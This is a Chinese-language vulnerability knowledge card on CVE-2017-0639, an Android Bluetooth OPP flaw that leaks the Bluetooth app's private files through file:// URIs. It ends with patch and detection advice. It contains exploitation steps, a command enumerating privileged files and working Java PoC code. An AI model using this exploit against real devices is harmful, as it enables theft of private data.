---
id: mobile-android-bluetooth-opp-launcher-send-private-file-uri-disclosure
title: CVE-2017-0639 Android 蓝牙 OPP 信息泄露：显式启动导出的 BluetoothOppLauncherActivity 并传 ACTION_SEND/EXTRA_STREAM 指向 bluetooth 用户私有文件的 file:// URI，targetSdkVersion 降到 23 避开 FileUriExposedException 后把 btopp.db、bt_config.conf 经蓝牙发出
type: scenario
domain: mobile
path: mobile/android
technique: bluetooth-opp-launcher-send-file-uri-private-file-disclosure
tags:
- android
- bluetooth
- opp
- info-disclosure
- cve-2017-0639
- file-uri
- intent
- local
- target-sdk
- aosp
cve:
- CVE-2017-0639
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
affected_versions: AOSP 4.4.4、5.0.2、5.1.1、6.0、6.0.1、7.0、7.1.1、7.1.2（原文「Updated AOSP versions」；BugID A-35310991）
verification:
  verified_by: verifier-V1517
  verified_at: '2026-12-22T08:31:53+08:00'
  notes: 已对照原文与本地截图核对：BluetoothOppLauncherActivity ACTION_SEND/ACTION_SEND_MULTIPLE→saveSendingFileInfo→generateFileInfo 的 file:// 分支无属主校验、targetSdkVersion 25→23 绕 FileUriExposedException、btopp.db/bt_config.conf 经蓝牙发出与截图一致；affected_versions 与原文 Updated AOSP versions 一致；未设其他版本。
url: /docs/mobile/android/mobile-android-bluetooth-opp-launcher-send-private-file-uri-disclosure/
draft: false
kb_aliases:
- CVE-2017-0639
- A-35310991
- Android 蓝牙信息泄露
- BluetoothOppLauncherActivity ACTION_SEND
- 蓝牙 App 私有文件泄露
- btopp.db bt_config.conf 蓝牙发送
- FileUriExposedException 绕过
- targetSdkVersion 23 file 协议 URI
- Bluetooth OPP file URI 泄露
---

## 一句话结论

Android 蓝牙 App 导出的 `BluetoothOppLauncherActivity` 对外部传入的 `ACTION_SEND`/`ACTION_SEND_MULTIPLE` Intent 只取 `EXTRA_STREAM` 的 Uri 交给 `BluetoothOppManager.saveSendingFileInfo` → `generateFileInfo`（该函数显式支持 `file://` scheme，读文件名/大小却不校验文件属主），攻击者 App 把 Uri 写成蓝牙 App 自己的私有文件（`file:///data/user_de/0/com.android.bluetooth/databases/btopp.db`、`file:///data/misc/bluedroid/bt_config.conf`），再把 App 的 `targetSdkVersion` 设为 23（低于 24）绕开 Android 7.0 的 `FileUriExposedException`，即可让蓝牙 App 把这些本属自己沙箱的私有文件当作待发送文件经蓝牙 OPP 发出去（CVE-2017-0639，本地信息泄露）。

## 原理

- **攻击面**：Android 的对外发送入口（短信、邮件、蓝牙）常接收别的 App 传来的"要发送的文件 URI"。蓝牙的入口是 `com.android.bluetooth` 的 `BluetoothOppLauncherActivity`：收到 `Intent.ACTION_SEND` 时取 `EXTRA_STREAM`（单个 `Uri`）与 type，收到 `ACTION_SEND_MULTIPLE` 时取 `EXTRA_STREAM`（`ArrayList<Uri>`），然后直接 `BluetoothOppManager.getInstance(this).saveSendingFileInfo(type, stream.toString(), false)` 并 `launchDevicePicker()`——全程不校验该 Uri 指向的文件是否属于调用方、调用方是否有权读取。
- **生成文件信息**：`saveSendingFileInfo` → `generateFileInfo(context, uri, type)`：`content` scheme 走 ContentResolver 查 DISPLAY_NAME/SIZE；`file` scheme 分支直接 `fileName = uri.getLastPathSegment(); contentType = type; File f = new File(uri.getPath()); length = f.length();`——完全按传入路径读文件属性，无属主检查。
- **为什么能读到 bluetooth 用户的私有文件**：蓝牙 App 以 `bluetooth` 用户运行，对 `/data/user_de/0/com.android.bluetooth/databases/btopp.db`、`/data/misc/bluedroid/bt_config.conf` 等有读权限；由它自己发起发送时是"自己读自己的"，不触发跨应用沙箱检查。攻击者 App 只提供了一个 file URI，真正打开文件的是持有权限的蓝牙 App——Android「应用数据相互隔离」因此被绕过。
- **FileUriExposedException 的门槛**：Android 7.0（API 24）起，`targetSdkVersion ≥ 24` 的 App 把 `file://` URI 放进 Intent 离开本进程时会触发 StrictMode 的 `FileUriExposedException`（`ClipData.prepareToLeaveProcess` → `Uri.checkFileUriExposed`），蓝牙 App 收不到。该检查只是 SDK 层机制、只看发起方与接收方而不看文件属主；把 PoC 的 `targetSdkVersion` 从 25 改成 23 重编译，file URI 即可发出。
- **同类问题**：2017-02 安全公告的 CVE-2017-0420（AOSP 邮件）/ CVE-2017-0414（AOSP 短信）就是同一类"发送/分享功能未校验传入文件 URI"的信息泄露（补丁注释：Don't allow file attachment from /data through GET_CONTENT；Thirdparty can attach private files from /data/data/com.android.messaging/ directory）。

## 触发条件

- 目标为受影响 AOSP 版本（原文 Updated AOSP versions：4.4.4、5.0.2、5.1.1、6.0、6.0.1、7.0、7.1.1、7.1.2；未打 2017-06 补丁）。
- 攻击者能在设备上安装恶意 App 并显式启动 `com.android.bluetooth` 的 `BluetoothOppLauncherActivity`（该 Activity 导出）。
- 蓝牙 App 私有目录中存在可读的关键文件（如 btopp.db、bt_config.conf；文中用 `find /data -user bluetooth -exec ls -al {} \;` 枚举候选）。
- Android 7.0+ 上恶意 App 的 `targetSdkVersion ≤ 23`（或换其它方式避开 file:// URI 暴露检查）。

## 利用步骤

1. 在可控设备上枚举 `bluetooth` 用户拥有的私有文件：`find /data -user bluetooth -exec ls -al {} \; 2>/dev/null`；原文选定 `file:///data/user_de/0/com.android.bluetooth/databases/btopp.db` 与 `file:///data/misc/bluedroid/bt_config.conf` 两个有实质内容的文件。
2. 写一个 App：点击按钮时构造 `Intent(Intent.ACTION_SEND)`，`setType("text/plain")`，`putExtra(Intent.EXTRA_STREAM, Uri.parse(PRIV_FILE_URI))`，`setComponent(new ComponentName("com.android.bluetooth", "com.android.bluetooth.opp.BluetoothOppLauncherActivity"))`，`startActivity(intent)`；多文件用 `ACTION_SEND_MULTIPLE` + `putParcelableArrayListExtra(Intent.EXTRA_STREAM, uris)`。
3. 直接运行会抛 `android.os.FileUriExposedException: file:///... exposed beyond app through ClipData.Item.getUri()`（targetSdkVersion ≥ 24 时）。
4. 把 `build.gradle` 的 `targetSdkVersion` 改为 23（原文 25 → 23）重新编译安装。
5. 运行 App，蓝牙 App 把传入 URI 对应的文件作为待发送文件并弹出设备选择器；选攻击者设备发送。原文截图 Outbound transfers 显示 btopp.db（20.00 KB）、bt_config.conf（341 B）、btopp.db（20.00 KB）均 `Sent complete`。

## PoC

原文 Java 代码（要点，targetSdkVersion 必须 ≤ 23）：

```java
private final static String PRIV_FILE_URI1 = "file:///data/user_de/0/com.android.bluetooth/databases/btopp.db";
private final static String PRIV_FILE_URI2 = "file:///data/misc/bluedroid/bt_config.conf";

// ACTION_SEND 单文件
Intent intent = new Intent(Intent.ACTION_SEND);
intent.setType("text/plain");
intent.putExtra(Intent.EXTRA_STREAM, Uri.parse(PRIV_FILE_URI1));
intent.setComponent(new ComponentName("com.android.bluetooth",
        "com.android.bluetooth.opp.BluetoothOppLauncherActivity"));
startActivity(intent);

// ACTION_SEND_MULTIPLE 多文件
Intent intent2 = new Intent(Intent.ACTION_SEND_MULTIPLE);
intent2.setType("text/plain");
ArrayList<Uri> uris = new ArrayList<Uri>();
uris.add(Uri.parse(PRIV_FILE_URI1));
uris.add(Uri.parse(PRIV_FILE_URI2));
intent2.putParcelableArrayListExtra(Intent.EXTRA_STREAM, uris);
intent2.setComponent(new ComponentName("com.android.bluetooth",
        "com.android.bluetooth.opp.BluetoothOppLauncherActivity"));
startActivity(intent2);
```

```gradle
// app/build.gradle —— 避开 Android 7.0 的 FileUriExposedException
android { defaultConfig { targetSdkVersion 23 } }
```

targetSdkVersion ≥ 24 时的异常（原文运行输出，摘录）：

```text
android.os.FileUriExposedException: file:///data/user_de/0/com.android.bluetooth/databases/btopp.db exposed beyond app through ClipData.Item.getUri()
    at android.os.StrictMode.onFileUriExposed(StrictMode.java:1799)
    at android.net.Uri.checkFileUriExposed(Uri.java:2346)
    at android.content.ClipData.prepareToLeaveProcess(ClipData.java:832)
    at android.content.Intent.prepareToLeaveProcess(Intent.java:8909)
```

## 变体与关联

- 关联 [[mobile-android-bluetooth-opp-launcher-action-open-fake-provider-grant-uri-escalation]]：同一个导出组件 `BluetoothOppLauncherActivity` 的 `ACTION_OPEN` 分支（CVE-2017-0645，提权：伪造 ContentProvider 让蓝牙 App 给外部存储文件授 URI 读写权限）。本卡是 `ACTION_SEND`/`ACTION_SEND_MULTIPLE` 分支（CVE-2017-0639，信息泄露：file:// 指向蓝牙私有文件）；动作、分支与后果不同，可互补。
- 同类历史：2017-02 公告 CVE-2017-0420（AOSP 邮件）/ CVE-2017-0414（AOSP 短信）——同类"发送/分享功能接收外部 URI 未做属主校验"的信息泄露。
- 变体：其它对外发送/分享入口（短信、邮件、分享面板、处理 `ACTION_SEND` 的 Activity）同样可测——换组件名与动作，观察是否会把调用方给的 file URI 当附件；`ACTION_SEND_MULTIPLE` 可一次夹带多个私有文件。
- 绕过 targetSdk 限制的其它思路：借 FileProvider/content URI 中转；或找系统 App 自身以旧 targetSdk 暴露的转发路径。
- 关联 [[mobile-android-bluetooth-cve-2017-0781-btname-remote-name-heap-overflow-callback-hijack]]、[[mobile-android-bluetooth-cve-2017-0785-sdp-continuation-state-stack-leak-base]]：同期 Android 蓝牙栈漏洞（无线侧），本卡为本地 App 层。

## 检测与防御

- 修复：应用 2017-06 AOSP 安全公告补丁（蓝牙 OPP LauncherActivity 对传入 file URI 做文件属主校验/不再接受调用方传入的非 content URI）。
- 防御：对导出组件传入的 URI 做属主/授权校验（content URI 的 grant 或 enforce 调用方权限）；拒绝 file:// scheme 或校验路径归属；不要把 `targetSdkVersion` 降到 24 以下（Play 也有最低目标版本要求）。
- 检测：设备上出现经蓝牙 OPP 外发 `btopp.db`、`bt_config.conf`、`/data/user_de/0/com.android.bluetooth/...` 等蓝牙私有文件的传输记录（Outbound transfers / btopp 数据库）；安装的 App `targetSdkVersion ≤ 23` 且显式指向蓝牙 OPP Activity。
